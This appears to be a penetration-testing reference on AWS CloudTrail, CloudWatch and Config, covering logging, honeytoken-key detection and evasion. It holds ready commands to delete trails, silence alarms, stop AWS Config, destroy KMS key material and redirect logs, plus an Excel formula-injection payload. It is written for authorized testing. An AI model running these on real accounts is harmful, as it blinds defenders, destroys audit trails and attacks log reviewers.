
# Cloud AWS Security & Detection — CloudTrail, CloudWatch & Config

Control Tower, Firewall Manager, GuardDuty, Inspector: `references/security-detection-guardrails.md`. Security Hub, Shield, Trusted Advisor, Cost Explorer, WAF: `references/security-detection-posture-edge.md`.

> [!CAUTION]
> Disabling/deleting/tampering with a client's logging/detection (stopping a
> CloudTrail trail, deleting a GuardDuty detector, suppressing findings,
> redirecting logs) removes the client's *own* visibility into everything —
> including concurrent unrelated incidents — for as long as it stays disabled.
> **Only attempt any evasion below with clear, specific written authorization**
> (not general engagement authorization) — check the rules of engagement
> first. If run, record it as `references/security-detection-posture-edge.md` § "Next steps" says.

## CloudTrail

CloudTrail is the account's audit trail: who did what API call, when,
from where, and with what agent (`eventName`, `eventSource`, `eventTime`,
`SourceIPAddress`, `userAgent`, `requestParameters`, `responseElements`).
Logs are batched roughly every 5 minutes and delivered to S3 about 15
minutes later, at:

```
BucketName/AWSLogs/AccountID/CloudTrail/RegionName/YYYY/MM/DD/AccountID_CloudTrail_RegionName_YYYYMMDDTHHMMZ_Random.json.gz
```

with bucket names following `aws-cloudtrail-logs-<accountid>-<random>`.
Hourly SHA-256 digest files provide log-integrity validation. CloudTrail
can forward to CloudWatch Logs (for alerting) and can be centralized
across an entire AWS Organization into a single bucket. **CloudTrail
Insights** flags anomalous write-event volume (e.g. a spike in
`TerminateInstance` calls) automatically.

**`sourceIPAddress` can be the caller's choice:** a holder of a key who calls through a VPC endpoint in a VPC of
their own is logged with the address their instance has there, from a private range or a public one they picked.
Before attributing the call to anyone's network, read `vpcEndpointId` and, where present, `vpcEndpointAccountId` (the
endpoint owner's account), and compare them with the client's endpoints. A policy that trusts a range
(`aws:VpcSourceIp`) holds only with the VPC, the endpoint or its owner pinned too (`aws:SourceVpc`, `aws:SourceVpce`,
`aws:VpceAccount`, `aws:VpceOrgID`; not every service supports the last two: check the one called).

```bash
# Enumeration
aws cloudtrail list-trails
aws cloudtrail describe-trails
aws cloudtrail get-event-selectors --trail-name <trail_name>
aws cloudtrail get-trail-status --name <trail_name>
aws cloudtrail get-insight-selectors --trail-name <trail_name>
aws cloudtrail list-event-data-stores

# Validate log integrity
aws cloudtrail validate-logs --trail-arn <trailARN> --start-time <start-time>
```

### Detecting honeytoken credentials before using them

Honeytoken AWS keys (Canarytokens, SpaceCrab, SpaceSiren)
trigger CloudTrail-adjacent alerting the moment they're
used. Before touching a found key, check whether it's one:

- **Account ID from the Key ID**: the account ID is encoded in the
  access key ID itself (base32-decode after stripping the 4-char
  prefix) — compare against known honeytoken-vendor account IDs without
  making a single API call.
- **Role/account naming patterns**: `canarytokens.org`/`canarytokens.com`
  strings or account IDs `534261010715`/`717712589309` (Canarytokens),
  `SpaceCrab` in the role name, SpaceSiren's UUID-pattern usernames, or
  any suspiciously random-looking generated name.
- **Don't generate a log in the victim account**: use the key against
  your *own* attacker-controlled AWS account first — the resulting
  `AccessDenied`/error response reveals the caller's account ID and name
  without ever touching the victim's CloudTrail.
- **AWS services that don't log to CloudTrail**: some service error
  responses leak the caller's ARN (account ID + name) without generating
  a CloudTrail event at all — check current coverage per engagement; known
  gaps get patched. Do not count on a non-production AWS endpoint as a quiet
  path.

### Evading/tampering with CloudTrail

> [!CAUTION]
> Everything in this subsection requires explicit written authorization
> — see the caution banner above. Stopping or deleting a client's audit
> trail is rarely something a rules-of-engagement document authorizes
> implicitly.

```bash
# Delete a trail outright
aws cloudtrail delete-trail --name <trail-name>

# Stop logging without deleting the trail (quieter, easily reversed by the client)
aws cloudtrail stop-logging --name <trail-name>

# Narrow multi-region/global-service coverage
aws cloudtrail update-trail --name <trail-name> --no-is-multi-region --no-include-global-services

# Scope event selectors down to read-only (write events go dark)
aws cloudtrail put-event-selectors --trail-name <trail_name> --event-selectors '[{"ReadWriteType": "ReadOnly"}]'
# Remove all selectors (also stops Insights)
aws cloudtrail put-event-selectors --trail-name <trail_name> --event-selectors '[]'

# Force early deletion of delivered logs via S3 lifecycle policy
aws s3api put-bucket-lifecycle --bucket <bucket_name> --lifecycle-configuration '{"Rules": [{"Status": "Enabled", "Prefix": "", "Expiration": {"Days": 7}}]}'
```

Other angles on the same theme: delete the destination S3 bucket, flip
the bucket policy to deny writes from the CloudTrail service principal,
or disable the KMS key used to encrypt the logs (SSE-KMS trails only).
**CloudTrail ransomware**: generate
an asymmetric KMS key, have CloudTrail encrypt log deliveries with it,
then delete the private key/KMS key material so nothing already
delivered can ever be decrypted — the same mechanism as S3-KMS
ransomware and KMS ransomware (see `references/storage-data.md`).

**Region-scoping gap**: an account can have multiple independent trails
enabled, and a trail that isn't multi-region only sees activity in the
regions it's scoped to — acting in a region with no active trail (or a
region excluded from an org-wide trail's scope) is a detection gap
whether or not anyone tampers with anything.

**Off-control-plane blind spot**: services that spin up their own
infrastructure (RDS databases, EKS Kubernetes API) accept direct,
non-AWS-API calls once you have connectivity/credentials for them — an
EKS API token used to talk straight to the Kubernetes API server, for
example, generates zero CloudTrail events because the traffic never
touches the AWS control plane.

CloudTrail's CSV export is also injectable: a trail name (or any other
logged field) containing an Excel formula payload
(`=cmd|'/C calc'|''`) executes when the exported CSV is opened locally —
a client-side attack on whoever reviews the logs.

## CloudWatch

CloudTrail-forwarded events commonly feed CloudWatch alarms watching for
security-group/NACL changes, EC2 lifecycle events, IAM/S3 policy
changes, console login failures, and failed-authorization API calls.
Alarms can trigger SNS notifications, Lambda functions, or
auto-scaling actions.

```bash
aws cloudwatch describe-alarms
aws cloudwatch describe-anomaly-detectors
aws cloudwatch describe-insight-rules
aws logs tail "<log_group_name>" --follow
aws events list-rules
```

### Evading/tampering with CloudWatch

> [!CAUTION]
> Same authorization bar as CloudTrail above — alarms and metric
> streams are frequently the client's actual paging/incident-response
> trigger, not just a passive record.

```bash
# Delete or neuter alarms outright
aws cloudwatch delete-alarms --alarm-names <value>
aws cloudwatch put-metric-alarm --alarm-name <value> --threshold 99 --period 10 \
  --evaluation-periods 8640 --datapoints-to-alarm 8640 ...   # threshold effectively unreachable

# Composite-alarm cycle trick: make A depend on B and B depend on A —
# neither can be deleted while the cycle exists, but a well-crafted
# cycle can also be used to make one leg permanently unreachable
aws cloudwatch put-composite-alarm --alarm-name <value> --alarm-rule <value>

# Silence alarm actions without touching the alarm definition
aws cloudwatch disable-alarm-actions --alarm-names <value>
aws cloudwatch set-alarm-state --alarm-name <value> --state-value OK --state-reason <value>

# Blind an anomaly detector for a specific window instead of disabling it outright
aws cloudwatch put-anomaly-detector --cli-input-json '{
  "SingleMetricAnomalyDetector": {...},
  "Configuration": {"ExcludedTimeRanges": [{"StartTime": "...", "EndTime": "..."}]}
}'

# Stop/delete metric streams and insight rules feeding external monitoring
aws cloudwatch delete-metric-stream --name <value>
aws cloudwatch stop-metric-streams --names <value>
aws cloudwatch delete-insight-rules --rule-names <value>
aws cloudwatch disable-insight-rules --rule-names <value>
```

`cloudwatch:PutMetricData` also allows flooding a metric stream with
junk data points, which can drown a legitimate signal in noise
(effectively a DoS on the metric) without ever touching the alarm
config itself.

**Log-destination redirection** is a quieter evasion, done at the
*producing* service: a Lambda function's `LoggingConfig` (`lambda:UpdateFunctionConfiguration`)
can be pointed at an attacker-chosen log group instead of the default
`/aws/lambda/<function>`, and VPC Flow Logs (`ec2:CreateFlowLogs`) can be
pointed at an attacker-controlled S3 bucket instead of (or as well as) the
intended CloudWatch/S3 destination — both leave the *original* monitoring
pipeline blind to that data stream while it's redirected. Service-specific
techniques covered in `references/serverless-containers.md` § "Logging-config redirection"
and `references/compute-ec2-data-ssm.md` § ENI / EIP considerations.

## AWS Config

AWS Config is region-specific and records a **Configuration Item (CI)**
— a JSON snapshot of a resource's metadata, attributes, relationships,
and current configuration — every time a supported resource changes.
CIs are stored in S3, streamed to SNS, and evaluated against **Config
Rules** (Lambda functions checking compliance, e.g.
`rds-storage-encrypted`, `encrypted-volumes`); non-compliant results are
kept, not deleted.

### Why it matters for detection risk

Config is a *change history*, independent of CloudTrail — even if
CloudTrail is blinded, a resource's compliance-relevant configuration
changes are still being snapshotted and evaluated here, and the
resulting CIs reference the CloudTrail event ID that caused them (a
correlation point for defenders).

### Disabling AWS Config

Config's actual recording is driven by a **configuration recorder** and a
**delivery channel**, both of which can be stopped or removed with
sufficient `config:*` permissions:

```bash
aws configservice stop-configuration-recorder --configuration-recorder-name <name>
aws configservice delete-configuration-recorder --configuration-recorder-name <name>
aws configservice delete-delivery-channel --delivery-channel-name <name>
```

> [!CAUTION]
> Same authorization bar as above. Config underpins Firewall Manager and
> Control Tower guardrail enforcement — disabling it can have knock-on
> effects on those services' ability to function, beyond losing the
> change-history record.
